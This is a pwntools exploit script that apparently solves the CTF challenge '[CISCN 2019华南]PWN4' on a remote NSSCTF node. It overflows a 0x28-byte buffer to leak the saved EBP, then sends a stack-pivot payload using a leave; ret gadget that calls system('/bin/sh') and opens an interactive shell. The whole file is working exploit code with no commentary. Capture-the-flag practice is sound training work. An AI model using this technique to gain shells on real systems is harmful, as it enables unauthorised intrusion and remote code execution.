from pwn import *
from LibcSearcher import *
context(arch = 'i386', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '23574')
elf = ELF(r'E:\ctf\pwn\[CISCN 2019华南]PWN4\[CISCN 2019华南]PWN4')
system_ = elf.symbols['system']

payload = flat(b'a' * 0x28)
p.sendafter(b"Welcome, my friend. What's your name?", payload)
p.recvuntil(payload)

ebp_addr = u32(p.recv(4))
print(hex(ebp_addr))
leave_addr = 0x080485FD
binsh_addr = ebp_addr - 0x28

payload2 = flat(
    ['a'*4,system_,'a'*4,ebp_addr-0x28,'/bin/sh']).ljust(0x28,b'\x00') + flat([ebp_addr-0x38,leave_addr])
print(payload2)
p.sendafter('\n',payload2)
p.interactive()